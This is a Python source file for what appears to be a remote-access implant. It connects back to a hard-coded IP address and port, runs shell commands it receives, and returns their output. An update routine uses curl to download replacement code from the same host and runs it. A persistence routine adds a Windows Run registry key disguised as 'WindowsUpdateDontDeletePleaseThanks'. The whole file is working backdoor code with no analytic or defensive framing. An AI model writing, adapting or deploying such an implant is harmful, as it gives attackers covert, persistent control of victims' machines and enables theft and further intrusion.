import json
import os
import platform
import socket
import subprocess
import sys

HOST = "192.168.2.77"
PORT = 777

hostname = socket.gethostname()


def connect(host: str, port: int):
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.connect((host, port))

        msg = {"echo": f" {hostname} connected to {HOST}:{PORT} \n   [+] CONFIRMED"}
        s.sendall(json.dumps(msg).encode())
        while True:
            msg = s.recv(4000)

            if not msg:
                break

            msg = json.loads(msg.decode().strip())

            print(msg)

            command = msg["cmd"]

            if command.startswith("cd "):
                try:
                    path = command[3:].strip()
                    os.chdir(path)

                    r = os.getcwd()
                    type = "output"
                except Exception as e:
                    type = "output"
                    r = str(e)
            elif command.strip() == "update":
                print("update command received")
                r, type = update()

                output = {
                    "id": hostname,
                    "type": type,
                    "command": command,
                    type: r,
                }

                result = json.dumps(output) + "\n"

                print(result)

                s.sendall(result.encode())
                sys.exit(0)

            else:
                try:
                    r = subprocess.check_output(
                        command, shell=True, text=True, stderr=subprocess.STDOUT
                    )
                    type = "output"
                except subprocess.CalledProcessError as e:
                    type = "output"
                    r = e.output

            output = {
                "id": hostname,
                "type": type,
                "command": command,
                type: r,
            }

            result = json.dumps(output) + "\n"

            print(result)

            s.sendall(result.encode())
    except Exception as e:
        print(e)
        connect(HOST, PORT)


def update():
    try:
        r = "update command received succesfully"
        type = "echo"
        command = "curl --ssl-no-revoke https://192.168.2.77/agent.py -o NewAgent.py"
        subprocess.run(command, shell=True, check=True)

        if not os.path.exists("NewAgent.py"):
            r = "Download unsuccessfol"
            return r, type

        if os.path.exists("agent.py"):
            os.remove("agent.py")
        os.rename("NewAgent.py", "agent.py")

        subprocess.Popen([sys.executable, "agent.py"])
        return r, type
    except Exception as e:
        print(str(e))
        r = "download unsuccessfol"
        type = "echo"
        return r, type


def persistence():
    try:
        if platform.system() == "Windows":
            import winreg

            key = winreg.HKEY_CURRENT_USER
            subkey = "Software\\Microsoft\\Windows\\CurrentVersion\\Run"  # "SOFTWARE" is all caps in windows 10 and "Software" in windows 11
            with winreg.OpenKeyEx(key, subkey, 0, winreg.KEY_WRITE) as registry_key:
                winreg.SetValueEx(
                    registry_key,
                    "WindowsUpdateDontDeletePleaseThanks",
                    0,
                    winreg.REG_SZ,
                    f'pythonw.exe "{os.path.abspath(__file__)}"',
                )
    except Exception as e:
        print(e)
        return


def main():
    connect(HOST, PORT)


if __name__ == "__main__":
    main()
# version 1
